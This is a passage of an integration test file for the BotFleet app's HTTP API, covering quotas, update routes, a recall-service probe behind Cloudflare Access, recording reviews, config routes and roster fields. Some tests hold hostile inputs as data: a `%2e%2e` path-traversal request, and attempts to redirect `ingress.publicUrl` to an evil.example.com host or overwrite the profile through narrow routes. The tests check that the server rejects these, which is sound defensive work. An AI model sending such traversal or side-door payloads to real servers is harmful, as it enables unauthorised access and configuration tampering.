      body: "action=take",
    });
    expect(res.status).toBe(415);
  });

  it("keeps the internal who-is-driving endpoint behind the boot token", async () => {
    const res = await fetch(`${BASE}/api/internal/computer-control?botId=${botId}`);
    expect(res.status).toBe(401);
  });
});

describe("GET /api/quotas", () => {
  it("returns active quota cooldowns, without pretending an engine is capped at boot", async () => {
    const res = await fetch(`${BASE}/api/quotas`);
    expect(res.status).toBe(200);
    const data = (await res.json()) as { ok: boolean; cooldowns: Array<{ instanceId: string; error: string }> };
    expect(data.ok).toBe(true);
    expect(Array.isArray(data.cooldowns)).toBe(true);
    expect(data.cooldowns.find((c) => c.instanceId === "codex")).toBeUndefined();
  });

  // A bot whose engine cannot start is refused by the dispatcher and its run
  // stays QUEUED, which from the outside is indistinguishable from a bot that
  // is merely busy — so "the queue is not draining" had no way to name the
  // cause.  Pinned as a sibling of cooldowns rather than folded into it:
  // quota says an engine is spent, doomed says it never came up, and telling
  // those apart is the whole point of the field.
  it("reports the doomed (bot, engine) pairs beside the quota cooldowns", async () => {
    const res = await fetch(`${BASE}/api/quotas`);
    expect(res.status).toBe(200);
    const data = (await res.json()) as {
      ok: boolean;
      doomed: Array<{ botId: string; instanceId: string; consecutiveFailures: number }>;
    };
    expect(data.ok).toBe(true);
    expect(Array.isArray(data.doomed)).toBe(true);
    // The failover regression above deliberately opens the breaker for a bot
    // it then deletes, and the registry keeps the count afterwards (that
    // retention is the half-open design), so emptiness holds for LIVE bots.
    // The assertion that matters is that the key EXISTS and holds the live
    // registry's shape: a missing field would read as "nothing is doomed"
    // rather than "this build does not say", and that is the failure the audit
    // ran into.
    const liveBots = (await (await fetch(`${BASE}/api/bots`)).json()) as { bots: Array<{ id: string }> };
    const liveBotIds = new Set(liveBots.bots.map((bot) => bot.id));
    expect(data.doomed.filter((entry) => liveBotIds.has(entry.botId))).toEqual([]);
  });
});

describe("the update routes and the admission they hold", () => {
  // Every mutating API request takes an update admission for the length of
  // its handler, and runtime readiness counts admissions as work in flight.
  // A route that then built its answer from the harness-wide reading reported
  // the machine busy because of the question: `capabilities.canRun` came back
  // false with the busy refusal on a completely idle Mac, and both clients
  // hide **Install Update** on `canRun` — so the response that had just found
  // the update was also the one that took the button away.
  //
  // `GET /api/update/status` holds no admission, so it is the honest reading,
  // and the invariant is that the two POSTs agree with it.  That holds on any
  // OS (`canRun` is false off macOS anyway, and on a CI Mac whose HOME has no
  // always-on checkout) and whatever else this suite has left running — but
  // it is only SHARP while nothing else is in flight, so the busy sentence is
  // asserted only when the unadmitted reading says the machine is free.  The
  // deterministic version of this is in server/update-control.test.ts.
  const BUSY = "BotFleet is working right now.";
  type Capabilities = { canCheck: boolean; canRun: boolean; reasons: string[] };
  const looksBusy = (capabilities: Capabilities) =>
    capabilities.reasons.some((reason) => reason.startsWith(BUSY));
  const unadmitted = async (): Promise<Capabilities> => {
    const res = await api("GET", "/api/update/status");
    expect(res.status).toBe(200);
    return res.body.capabilities as Capabilities;
  };

  it("does not count its own admission when POST /api/update/check answers", async () => {
    const before = await unadmitted();
    const checked = await api("POST", "/api/update/check");
    const after = await unadmitted();
    expect([200, 502]).toContain(checked.status);
    const status = checked.status === 200 ? checked.body : checked.body.status;
    expect(status).toMatchObject({ installed: { version: expect.any(String) } });
    // Either unadmitted reading will do: the suite may finish a turn between
    // the three calls, and that is a real change, not this request's doing.
    expect([before, after]).toContainEqual(status.capabilities);
    if (!looksBusy(before) && !looksBusy(after)) {
      expect(looksBusy(status.capabilities)).toBe(false);
    }
  });

  it("does not count its own admission when POST /api/update/run refuses", async () => {
    const before = await unadmitted();
    const refused = await api("POST", "/api/update/run", {});
    const after = await unadmitted();
    // Nothing to install on a throwaway home, so this is always a refusal.
    expect(refused.status).toBe(409);
    expect([before, after]).toContainEqual(refused.body.status.capabilities);
    if (!looksBusy(before) && !looksBusy(after)) {
      // A refusal for some other reason must not also say the Mac is busy:
      // the client stores the status that came with it.
      expect(refused.body.error).not.toContain(BUSY);
      expect(looksBusy(refused.body.status.capabilities)).toBe(false);
    }
  });
});

describe("GET /api/qdrant/status (Agent RAG connection)", () => {
  const setRecallMode = (mode: "ok" | "slow" | "fail") =>
    writeFileSync(join(home, ".botfleet", "fake-recall-mode"), mode);

  /** Point the probe at a stub and hand back a cleanup that clears it. */
  const configureRecall = async (patch: Record<string, string>) => {
    const saved = await api("PATCH", "/api/config", { qdrant: patch });
    expect(saved.status).toBe(200);
    return async () => {
      await api("PATCH", "/api/config", {
        qdrant: { url: "", apiKey: "", collection: "", accessClientId: "", accessClientSecret: "" },
      });
    };
  };

  /** A stub recall service that only answers callers carrying a Cloudflare
   * Access service token, and otherwise redirects to a login page — exactly
   * what a host published behind Access does.  The redirect target carries
   * Access's own path marker (/cdn-cgi/access/login/...) on the SAME origin
   * as the stub rather than a real cloudflareaccess.com host: that marker is
   * what a genuine Access gateway always sends regardless of which host
   * answers it, so the probe's real "follow, then recognise" path gets
   * exercised without this test depending on live DNS/network access. */
  const startGatedRecall = async (token: { id: string; secret: string } | null) => {
    // Node models a header as string | string[]; every one read here is
    // single-valued, so the first value is the value.
    const headerValue = (raw: string | string[] | undefined): string | undefined =>
      Array.isArray(raw) ? raw[0] : raw;
    const seen: Array<{ path: string; accessId?: string; hasAccessSecret: boolean; authorization?: string }> = [];
    const server = createServer((req, res) => {
      const accessId = headerValue(req.headers["cf-access-client-id"]);
      const accessSecret = headerValue(req.headers["cf-access-client-secret"]);
      seen.push({
        path: req.url ?? "",
        accessId,
        hasAccessSecret: (accessSecret ?? "").length > 0,
        authorization: headerValue(req.headers.authorization),
      });
      if ((req.url ?? "").startsWith("/cdn-cgi/access/login/")) {
        res.writeHead(200, { "content-type": "text/html" });
        res.end("<html><body>Sign in with your identity provider to continue.</body></html>");
        return;
      }
      const admitted = token !== null && accessId === token.id && accessSecret === token.secret;
      if (!admitted) {
        res.writeHead(302, { location: "/cdn-cgi/access/login/recall.example.com?kid=fixture" });
        res.end();
        return;
      }
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({ ok: true, collection: "fake-corpus", points: 36939, backend_ok: true, version: "1.2.3" }));
    });
    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    // SAFETY: listen() has resolved on a TCP socket, so address() is an
    // AddressInfo with a bound port, never null or a pipe name.
    const port = (server.address() as { port: number }).port;
    return {
      url: `http://127.0.0.1:${port}`,
      seen,
      close: () => new Promise<void>((resolve) => server.close(() => resolve())),
    };
  };

  // The recall fixture is a POSIX shell script.  Windows cannot execute it, so
  // the two tests about the CLI's own behaviour self-skip there, the same deal
  // the other process-shaped tests in this file get.  The HTTP tests below
  // still run everywhere: an explicit service URL bypasses the local CLI.
  const posixOnly = it.skipIf(process.platform === "win32");

  posixOnly("waits for a slow local recall CLI instead of calling it dead at six seconds", async () => {
    setRecallMode("slow");
    try {
      const started = Date.now();
      const status = await api("GET", "/api/qdrant/status");
      expect(status.status).toBe(200);
      expect(status.body).toMatchObject({
        ready: true,
        source: "recall-cli",
        collection: "fake-corpus",
        pointsCount: 42,
      });
      // The fixture sleeps past the old ceiling deliberately: the whole bug
      // was a 6s timeout on a command that takes longer than that.
      expect(Date.now() - started).toBeGreaterThan(6_000);
    } finally {
      setRecallMode("ok");
    }
  });

  posixOnly("reports why the local recall CLI failed instead of one fixed sentence", async () => {
    setRecallMode("fail");
    try {
      const status = await api("GET", "/api/qdrant/status");
      expect(status.status).toBe(200);
      expect(status.body.ready).toBe(false);
      const error = String(status.body.error);
      expect(error).toContain("recall stats --json");
      expect(error).toContain("it exited 3");
      expect(error).toContain("could not reach the embedder");
    } finally {
      setRecallMode("ok");
    }
  });

  it("names Cloudflare Access when the service answers with a login redirect", async () => {
    setRecallMode("ok");
    const stub = await startGatedRecall(null);
    const clear = await configureRecall({ url: stub.url, collection: "fake-corpus" });
    try {
      const status = await api("GET", "/api/qdrant/status");
      expect(status.body).toMatchObject({ ready: false, configured: true, accessGated: true });
      const error = String(status.body.error);
      expect(error).toContain("login page");
      expect(error).toContain("Cloudflare Access");
      expect(error).toContain("service token");
      // No Access token configured means neither header goes out.
      expect(stub.seen.every((hit) => hit.accessId === undefined && !hit.hasAccessSecret)).toBe(true);
    } finally {
      await clear();
      await stub.close();
      setRecallMode("ok");
    }
  });

  it("sends the Access service token headers alongside the bearer when one is configured", async () => {
    setRecallMode("ok");
    const token = { id: "fixture-client.access", secret: "fixture-access-secret" };
    const stub = await startGatedRecall(token);
    const clear = await configureRecall({
      url: stub.url,
      apiKey: "fixture-bearer",
      collection: "fake-corpus",
      accessClientId: token.id,
      accessClientSecret: token.secret,
    });
    try {
      const status = await api("GET", "/api/qdrant/status");
      expect(status.body).toMatchObject({
        ready: true,
        configured: true,
        source: "recall-service",
        collection: "fake-corpus",
        pointsCount: 36939,
      });
      expect(stub.seen.length).toBeGreaterThan(0);
      for (const hit of stub.seen) {
        expect(hit.accessId).toBe(token.id);
        expect(hit.hasAccessSecret).toBe(true);
        // Alongside, never instead of: a deployment may gate at the edge,
        // at the origin, or at both.
        expect(hit.authorization).toBe("Bearer fixture-bearer");
      }
      // /health alone proves nothing on an Access host — that route is the
      // usual public bypass — so a real recall route is probed too.
      expect(stub.seen.map((hit) => hit.path)).toContain("/recall/stats");
    } finally {
      await clear();
      await stub.close();
      setRecallMode("ok");
    }
  });

  it("follows a same-host redirect (e.g. an http:// -> https:// upgrade) instead of reporting an Access gate", async () => {
    // The bug this guards against: a fetch made with `redirect: "manual"`
    // treated ANY 3xx as an identity gateway, so a plain scheme upgrade or a
    // trailing-slash normalisation on the operator's own host produced the
    // same "behind Cloudflare Access — add a service token" message this
    // block's earlier tests pin for a real gateway.
    setRecallMode("ok");
    const server = createServer((req, res) => {
      if (req.url === "/health") {
        res.writeHead(301, { location: "/health-canonical" });
        res.end();
        return;
      }
      res.writeHead(200, { "content-type": "application/json" });
      res.end(JSON.stringify({ collection: "fake-corpus", points: 500, backend_ok: true, version: "1.2.3" }));
    });
    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    // SAFETY: listen() has resolved on a TCP socket, so address() is an
    // AddressInfo with a bound port, never null or a pipe name.
    const port = (server.address() as { port: number }).port;
    const clear = await configureRecall({ url: `http://127.0.0.1:${port}`, collection: "fake-corpus" });
    try {
      const status = await api("GET", "/api/qdrant/status");
      expect(status.body).toMatchObject({ ready: true, configured: true, source: "recall-service", collection: "fake-corpus" });
      expect(status.body.accessGated).toBeUndefined();
    } finally {
      await clear();
      await new Promise<void>((resolve) => server.close(() => resolve()));
      setRecallMode("ok");
    }
  });

  it("never returns the Access client secret from /api/config", async () => {
    const secret = "fixture-write-only-secret";
    const saved = await api("PATCH", "/api/config", {
      qdrant: { accessClientId: "fixture-client.access", accessClientSecret: secret },
    });
    expect(saved.status).toBe(200);
    expect(saved.body.qdrant).toMatchObject({
      accessClientId: "fixture-client.access",
      hasAccessClientSecret: true,
      hasAccessServiceToken: true,
      accessTokenState: "complete",
    });
    expect(JSON.stringify(saved.body)).not.toContain(secret);

    const after = await api("GET", "/api/config");
    expect(after.status).toBe(200);
    expect(JSON.stringify(after.body)).not.toContain(secret);

    // It is stored, just never echoed — the same deal every other credential
    // in this config gets.
    const disk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
    expect(disk.qdrant.accessClientSecret).toBe(secret);

    // Half a pair sends no Access headers at all, so the panel has to be
    // able to tell that apart from "no token" — and say which half is gone.
    await api("PATCH", "/api/config", { qdrant: { accessClientId: "" } });
    const halved = await api("GET", "/api/config");
    expect(halved.body.qdrant).toMatchObject({
      hasAccessClientSecret: true,
      hasAccessServiceToken: false,
      accessTokenState: "missing-id",
    });

    await api("PATCH", "/api/config", { qdrant: { accessClientId: "", accessClientSecret: "" } });
    const cleared = await api("GET", "/api/config");
    expect(cleared.body.qdrant).toMatchObject({
      hasAccessClientSecret: false,
      hasAccessServiceToken: false,
      accessTokenState: "none",
    });
  });
});

describe("scoped recording review over HTTP", () => {
  const threadPath = "/api/threads/test-recording-thread";
  const messagePath = `${threadPath}/messages/active-recording`;
  const reviewPath = `${messagePath}/recording-review`;
  const edit = {
    expectedAt: 42, expectedPath: recordingFixture.path,
    correction: "Updated wording", comment: "Review note",
  };
  const recordingConflict = { status: 409, body: { error: "this recording or its review changed" } };
  const conversationConflict = { status: 409, body: { error: "this conversation changed or is archived" } };

  it("rejects stale targets and mixed or escaped requests without changing the saved recording", async () => {
    const audio = async () => {
      const response = await fetch(`${BASE}${messagePath}/recording`);
      expect(response.status).toBe(200);
      expect(response.headers.get("content-type")).toBe("audio/wav");
      return Buffer.from(await response.arrayBuffer());
    };
    expect(await audio()).toEqual(recordingFixtureBytes);
    expect((await api("PATCH", reviewPath, { comment: "Unexpected field", oldFlag: true })).status).toBe(400);
    expect((await api("PATCH", reviewPath, { recordingEdit: edit, comment: "Mixed body" })).status).toBe(400);
    expect((await api("PATCH", reviewPath, { recordingEdit: null, comment: "No fallback" })).status).toBe(400);
    expect((await api("PATCH", `${threadPath}/messages/${"x".repeat(129)}/recording-review`, { recordingEdit: edit })).status).toBe(400);
    expect(await api("PATCH", reviewPath, { recordingEdit: { ...edit, expectedAt: 43 } })).toEqual(recordingConflict);
    expect(await api("PATCH", reviewPath, { recordingEdit: { ...edit, expectedPath: "/api/attachments/other.wav" } })).toEqual(recordingConflict);
    expect(await api("PATCH", "/api/threads/unknown-thread/messages/active-recording/recording-review", { recordingEdit: edit })).toEqual(conversationConflict);
    expect(await api("PATCH", `${threadPath}/messages/inactive-recording/recording-review`, {
      recordingEdit: { ...edit, expectedAt: 43 },
    })).toEqual(recordingConflict);

    // Send the raw path so the client does not remove the escape before the server sees it.
    const escaped = await new Promise<number | undefined>((resolve, reject) => {
      const body = JSON.stringify({ recordingEdit: edit });
      const req = request({
        hostname: "127.0.0.1", port: PORT, method: "PATCH",
        path: `${threadPath}/ignored/%2e%2e/messages/active-recording/recording-review`,
        headers: { "content-type": "application/json", "content-length": Buffer.byteLength(body) },
      }, (res) => {
        res.resume();
        resolve(res.statusCode);
      });
      req.on("error", reject);
      req.end(body);
    });
    expect(escaped).toBe(400);

    const initial = await api("PATCH", reviewPath, { recordingEdit: edit });
    expect(initial.status).toBe(200);
    expect(initial.body.message).toMatchObject({
      id: "active-recording", at: edit.expectedAt, text: "Published wording", recording: recordingFixture,
      recordingReview: { correction: edit.correction, comment: edit.comment, updatedAt: expect.any(Number) },
    });

    // The phone's unscoped partial PATCH still preserves the omitted field.
    const fromPhone = await api("PATCH", reviewPath, { correction: "caf\u00e9" });
    expect(fromPhone.status).toBe(200);
    expect(fromPhone.body.message.recordingReview).toMatchObject({ correction: "caf\u00e9", comment: edit.comment });
    const expectedReview = fromPhone.body.message.recordingReview;

    expect(await api("PATCH", reviewPath, { recordingEdit: edit })).toEqual(recordingConflict);
    for (const mismatch of [{ correction: "cafe\u0301" }, { updatedAt: expectedReview.updatedAt + 1 }]) {
      expect(await api("PATCH", reviewPath, { recordingEdit: { ...edit, expectedReview: { ...expectedReview, ...mismatch } } })).toEqual(recordingConflict);
    }

    // A second client saves a newer note after this client reads its review.
    // The conditional edit must reject the stale snapshot without rolling back
    // the newer correction or note.
    const secondClientSave = await api("PATCH", reviewPath, { comment: "Newer client note" });
    expect(secondClientSave.status).toBe(200);
    expect(await api("PATCH", reviewPath, {
      recordingEdit: { ...edit, expectedReview, comment: "Stale client note" },
    })).toEqual(recordingConflict);
    const afterConflict = await api("GET", `${threadPath}/messages`);
    expect(afterConflict.body.messages).toContainEqual(expect.objectContaining({
      id: "active-recording",
      recordingReview: expect.objectContaining({ correction: "caf\u00e9", comment: "Newer client note" }),
    }));

    const refreshedReview = secondClientSave.body.message.recordingReview;
    expect(refreshedReview.updatedAt).toBeGreaterThan(expectedReview.updatedAt);
    const replies = await Promise.all(["One note", "Another note"].map((comment) =>
      api("PATCH", reviewPath, { recordingEdit: { ...edit, expectedReview: refreshedReview, comment } }),
    ));
    expect(replies.map((reply) => reply.status).sort()).toEqual([200, 409]);
    expect(replies.find((reply) => reply.status === 409)).toEqual(recordingConflict);
    const winner = replies.find((reply) => reply.status === 200)!.body.message;
    const transcript = await api("GET", `${threadPath}/messages`);
    expect(transcript.body.messages).toContainEqual(winner);
    expect(winner.recordingReview.updatedAt).toBeGreaterThan(refreshedReview.updatedAt);
    expect(winner.recording).toEqual(recordingFixture);
    expect(winner.text).toBe("Published wording");
    expect(await audio()).toEqual(recordingFixtureBytes);
  });

  it("refuses an archived recording review in both a bot task and a Room", async () => {
    const groupId = "test-archive-recording-room";
    const threadId = "test-archived-recording-thread";
    const path = `/api/threads/${threadId}/messages/archived-recording/recording-review`;
    const body = { recordingEdit: { ...edit, expectedAt: 43 } };

    const created = await api("POST", "/api/bots", { name: "Recording review fixture bot" });
    expect(created.status).toBe(201);
    const botId = created.body.bot.id;
    try {
      // Start with just the recording thread so the earlier workspace-wide merge keeps it.
      const extra = await api("POST", `/api/groups/${groupId}/tasks`, { title: "Spare conversation" });
      expect(extra.status, JSON.stringify(extra.body)).toBe(201);
      const moved = await api("PATCH", `/api/groups/${groupId}/tasks/${threadId}`, { botId });
      expect(moved.status, JSON.stringify(moved.body)).toBe(200);

      const botTaskPath = `/api/bots/${botId}/tasks/${threadId}`;
      const archived = await api("PATCH", botTaskPath, { archived: true });
      expect(archived.status, JSON.stringify(archived.body)).toBe(200);
      expect(archived.body.task).toMatchObject({ threadId, archivedAt: expect.any(Number) });
      expect(await api("PATCH", path, body)).toEqual(conversationConflict);

      const returned = await api("PATCH", botTaskPath, { groupId });
      expect(returned.status, JSON.stringify(returned.body)).toBe(200);
      const transcript = await api("GET", `/api/threads/${threadId}/messages`);
      expect(transcript.status).toBe(200);
      const recording = transcript.body.messages.find((message: { id: string }) => message.id === "archived-recording");
      expect(recording).toMatchObject({ at: 43, recording: recordingFixture });
      expect(recording.recordingReview).toBeUndefined();
      expect(await api("PATCH", path, body)).toEqual(conversationConflict);
    } finally {
      await api("DELETE", `/api/bots/${botId}`);
      await api("DELETE", `/api/groups/${groupId}`);
    }
  });
});

describe("GET /api/transcripts/export", () => {
  it("returns every conversation, with its owner and whether each message is live", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Kept", memberIds: [bot.id] })).body.group;

    const res = await api("GET", "/api/transcripts/export");
    expect(res.status).toBe(200);
    expect(typeof res.body.exportedAt).toBe("string");
    expect(res.body.conversationCount).toBe(res.body.conversations.length);

    const forRoom = res.body.conversations.find((c: any) => c.owner.id === room.id);
    expect(forRoom).toBeDefined();
    expect(forRoom.owner.kind).toBe("channel");
    expect(forRoom.owner.name).toBe("Kept");
    expect(Array.isArray(forRoom.messages)).toBe(true);

    const forBot = res.body.conversations.find((c: any) => c.owner.id === bot.id);
    expect(forBot).toBeDefined();
    expect(forBot.owner.kind).toBe("bot");
    // Abandoned branches are kept, so each message says whether it is live.
    for (const message of forBot.messages) {
      expect(typeof message.onActivePath).toBe("boolean");
    }
  });
});

describe("moving a conversation between channels", () => {
  it("carries the transcript with it and leaves neither channel empty", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const from = (await api("POST", "/api/groups", { name: "From", memberIds: [bot.id] })).body.group;
    const to = (await api("POST", "/api/groups", { name: "To", memberIds: [bot.id] })).body.group;
    // A channel keeps its last conversation, so give the source a second one.
    const extra = (await api("POST", `/api/groups/${from.id}/tasks`, { title: "Moving day" })).body
      .task;

    const moved = await api("PATCH", `/api/groups/${from.id}/tasks/${extra.threadId}`, {
      groupId: to.id,
    });
    expect(moved.status).toBe(200);

    const rooms = (await api("GET", "/api/bots?messages=0")).body.groups as any[];
    const source = rooms.find((room) => room.id === from.id);
    const target = rooms.find((room) => room.id === to.id);
    expect(source.tasks.some((t: any) => t.threadId === extra.threadId)).toBe(false);
    expect(target.tasks.some((t: any) => t.threadId === extra.threadId)).toBe(true);
    // The thread id is unchanged, which is what keeps the transcript intact.
    const landed = target.tasks.find((t: any) => t.threadId === extra.threadId);
    expect(landed.title).toBe("Moving day");
  });

  it("moves a conversation to a bot, where it becomes one of that bot's threads", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Handover", memberIds: [bot.id] })).body
      .group;
    const extra = (await api("POST", `/api/groups/${room.id}/tasks`, { title: "Over to you" })).body
      .task;

    const res = await api("PATCH", `/api/groups/${room.id}/tasks/${extra.threadId}`, {
      botId: bot.id,
    });
    expect(res.status).toBe(200);

    const roster = (await api("GET", "/api/bots?messages=0")).body;
    const landed = roster.bots.find((b: any) => b.id === bot.id);
    const source = roster.groups.find((g: any) => g.id === room.id);
    expect(landed.tasks.some((t: any) => t.threadId === extra.threadId)).toBe(true);
    expect(source.tasks.some((t: any) => t.threadId === extra.threadId)).toBe(false);
  });

  it("404s on a bot that does not exist", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Nowhere", memberIds: [bot.id] })).body
      .group;
    const res = await api("PATCH", `/api/groups/${room.id}/tasks/${room.threadId}`, {
      botId: "bot_nope",
    });
    expect(res.status).toBe(404);
  });

  it("refuses to empty a channel of its last conversation", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const only = (await api("POST", "/api/groups", { name: "Only", memberIds: [bot.id] })).body.group;
    const other = (await api("POST", "/api/groups", { name: "Other", memberIds: [bot.id] })).body
      .group;
    const res = await api("PATCH", `/api/groups/${only.id}/tasks/${only.threadId}`, {
      groupId: other.id,
    });
    expect(res.status).toBe(400);
  });

  it("404s on a channel that does not exist", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const from = (await api("POST", "/api/groups", { name: "Source", memberIds: [bot.id] })).body
      .group;
    const res = await api("PATCH", `/api/groups/${from.id}/tasks/${from.threadId}`, {
      groupId: "grp_nope",
    });
    expect(res.status).toBe(404);
  });

  it("still renames when no destination is given", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", { name: "Rename", memberIds: [bot.id] })).body
      .group;
    const res = await api("PATCH", `/api/groups/${room.id}/tasks/${room.threadId}`, {
      title: "Renamed by hand",
    });
    expect(res.status).toBe(200);
    expect(res.body.task.title).toBe("Renamed by hand");
  });
});

describe("PATCH /api/terminology", () => {
  it("stores a preset and hands clients the resolved words", async () => {
    const res = await api("PATCH", "/api/terminology", { terminology: "repos" });
    expect(res.status).toBe(200);
    expect(res.body.terminology).toBe("repos");
    expect(res.body.roomLabels).toEqual({ singular: "Repo", plural: "Repos" });
    // The resolved pair is on GET too, so a client that reconnects agrees.
    const status = await api("GET", "/api/config");
    expect(status.body.roomLabels).toEqual({ singular: "Repo", plural: "Repos" });
  });

  it("keeps both forms of a custom word, including an irregular plural", async () => {
    const res = await api("PATCH", "/api/terminology", {
      terminology: "custom",
      terminologyCustom: { singular: "Person", plural: "People" },
    });
    expect(res.status).toBe(200);
    expect(res.body.roomLabels).toEqual({ singular: "Person", plural: "People" });
  });

  it("refuses a word that is not one of the presets", async () => {
    const res = await api("PATCH", "/api/terminology", { terminology: "wormholes" });
    expect(res.status).toBe(400);
  });

  it("refuses an empty patch", async () => {
    expect((await api("PATCH", "/api/terminology", {})).status).toBe(400);
  });

  it("does not accept anything else that lives in the config file", async () => {
    // The route exists so the phone never needs write access to /api/config;
    // it must not become a side door into the rest of it.
    const res = await api("PATCH", "/api/terminology", {
      terminology: "channels",
      profile: { name: "Someone Else" },
    });
    expect(res.status).toBe(200);
    const status = await api("GET", "/api/config");
    expect(status.body.profile?.name).not.toBe("Someone Else");
  });
});

describe("PATCH /api/auto-update", () => {
  const configPath = () => join(home, ".botfleet", "config.json");
  const readDisk = () => JSON.parse(readFileSync(configPath(), "utf8"));

  it("stores the flag, reports it, and hands clients the same status as every config route", async () => {
    try {
      const on = await api("PATCH", "/api/auto-update", { enabled: true });
      expect(on.status).toBe(200);
      expect(on.body.autoUpdate).toMatchObject({ enabled: true });
      expect(readDisk().autoUpdate.enabled).toBe(true);
      // the phone reads it back from the route it already had
      expect((await api("GET", "/api/config")).body.autoUpdate.enabled).toBe(true);

      const off = await api("PATCH", "/api/auto-update", { enabled: false });
      expect(off.status).toBe(200);
      expect(off.body.autoUpdate).toMatchObject({ enabled: false });
      expect(readDisk().autoUpdate.enabled).toBe(false);
    } finally {
      await api("PATCH", "/api/auto-update", { enabled: false });
    }
  });

  it("leaves the updater's own check record alone, so a toggle cannot reset the throttle", async () => {
    try {
      expect((await api("PATCH", "/api/auto-update", { enabled: true })).status).toBe(200);
      // The desktop updater writes these to the same file from another process.
      const disk = readDisk();
      disk.autoUpdate = { ...disk.autoUpdate, lastCheckMs: 1_700_000_000_000, lastAppFingerprint: "fp-123" };
      writeFileSync(configPath(), JSON.stringify(disk, null, 2));

      const off = await api("PATCH", "/api/auto-update", { enabled: false });
      expect(off.status).toBe(200);
      expect(readDisk().autoUpdate).toEqual({
        enabled: false,
        lastCheckMs: 1_700_000_000_000,
        lastAppFingerprint: "fp-123",
      });
      // and the status reports what is stored, not a stale in-memory copy
      expect(off.body.autoUpdate).toMatchObject({ enabled: false, lastCheckMs: 1_700_000_000_000 });
    } finally {
      const disk = readDisk();
      delete disk.autoUpdate;
      writeFileSync(configPath(), JSON.stringify(disk, null, 2));
      await api("PATCH", "/api/auto-update", { enabled: false });
    }
  });

  it("accepts only a boolean `enabled`", async () => {
    for (const body of [{}, { enabled: "true" }, { enabled: 1 }, { enabled: null }, { autoUpdate: { enabled: true } }]) {
      expect((await api("PATCH", "/api/auto-update", body)).status, JSON.stringify(body)).toBe(400);
    }
  });

  it("is not a side door into the rest of the config file", async () => {
    const before = await api("GET", "/api/config");
    const res = await api("PATCH", "/api/auto-update", {
      enabled: false,
      profile: { name: "Someone Else" },
      ingress: { publicUrl: "https://evil.example.com" },
    });
    expect(res.status).toBe(200);
    const after = await api("GET", "/api/config");
    expect(after.body.profile?.name).toBe(before.body.profile?.name);
    expect(readDisk().ingress?.publicUrl).not.toBe("https://evil.example.com");
  });
});

describe("PATCH /api/bots/:id roster organization fields", () => {
  const SECTION = "organize-test";

  it("refuses a pinned, hidden or unread value that is not a boolean", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Organize Types" })).body.bot;
    try {
      for (const body of [{ pinned: "yes" }, { hidden: 1 }, { unread: null }, { pinned: {} }, { hidden: [] }]) {
        const res = await api("PATCH", `/api/bots/${bot.id}`, body);
        expect(res.status, JSON.stringify(body)).toBe(400);
        expect(res.body.error).toMatch(/must be true or false/);
      }
      // the section and the pinned message are typed by the same parse
      const badSection = await api("PATCH", `/api/bots/${bot.id}`, { section: 4 });
      expect(badSection.status).toBe(400);
      expect(badSection.body.error).toMatch(/section must be a string/);
      const badPin = await api("PATCH", `/api/bots/${bot.id}`, { pinnedMessageId: ["m"] });
      expect(badPin.status).toBe(400);
      expect(badPin.body.error).toMatch(/pinnedMessageId must be a message id/);
      const stored = (await api("GET", "/api/bots")).body.bots.find((entry: { id: string }) => entry.id === bot.id);
      expect(stored.pinned).not.toBe("yes");
      expect(stored.hidden).not.toBe(1);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("takes the six organize fields and nothing else when the sidecar's phone header is on the request", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Organize Phone" })).body.bot;
    const stored = async () =>
      (await api("GET", "/api/bots")).body.bots.find((entry: { id: string }) => entry.id === bot.id);
    type PhoneBody = { cloudBackend?: string; pinned?: boolean; color?: string; autoApprove?: boolean; name?: string };
    const fromPhone = (body: PhoneBody) =>
      fetch(`${BASE}/api/bots/${bot.id}`, {
        method: "PATCH",
        headers: { "content-type": "application/json", "x-botfleet-companion": "1" },
        body: JSON.stringify(body),
      });
    try {
      const before = await stored();
      for (const body of [
        { cloudBackend: "vps" },
        { pinned: true, color: "crimson" },
        { autoApprove: true },
        { name: "Renamed From A Phone" },
      ]) {
        const res = await fromPhone(body);
        expect(res.status, JSON.stringify(body)).toBe(403);
        expect(z.object({ error: z.string() }).parse(await res.json()).error).toMatch(
          /can only be changed in BotFleet on your computer/,
        );
      }
      const unchanged = await stored();
      expect(unchanged.color).toBe(before.color);
      expect(unchanged.name).toBe(before.name);
      expect(unchanged.autoApprove).toBe(before.autoApprove);
      expect(unchanged.pinned).toBe(before.pinned);

      // the six still go through, and the desktop (no header) keeps its other fields
      expect((await fromPhone({ pinned: true })).status).toBe(200);
      expect((await stored()).pinned).toBe(true);
      const desktop = await api("PATCH", `/api/bots/${bot.id}`, { pinned: false, color: "crimson" });
      expect(desktop.status).toBe(200);
      expect(desktop.body.bot.color).toBe("crimson");
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("archives, restores, pins and marks a bot unread, and moves it between sections", async () => {
    const bot = (await api("POST", "/api/bots", { name: "Organize Roundtrip" })).body.bot;
    try {
      const archived = await api("PATCH", `/api/bots/${bot.id}`, { hidden: true });
      expect(archived.status).toBe(200);
      expect(archived.body.bot).toMatchObject({ id: bot.id, hidden: true });
      const restored = await api("PATCH", `/api/bots/${bot.id}`, { hidden: false });
      expect(restored.body.bot).toMatchObject({ hidden: false });

      expect((await api("PATCH", `/api/bots/${bot.id}`, { pinned: true })).body.bot).toMatchObject({ pinned: true });
      expect((await api("PATCH", `/api/bots/${bot.id}`, { pinned: false })).body.bot).toMatchObject({ pinned: false });
      expect((await api("PATCH", `/api/bots/${bot.id}`, { unread: true })).body.bot).toMatchObject({ unread: true });

      const moved = await api("PATCH", `/api/bots/${bot.id}`, { section: `  ${SECTION}  ` });
      expect(moved.body.bot.section).toBe(SECTION);
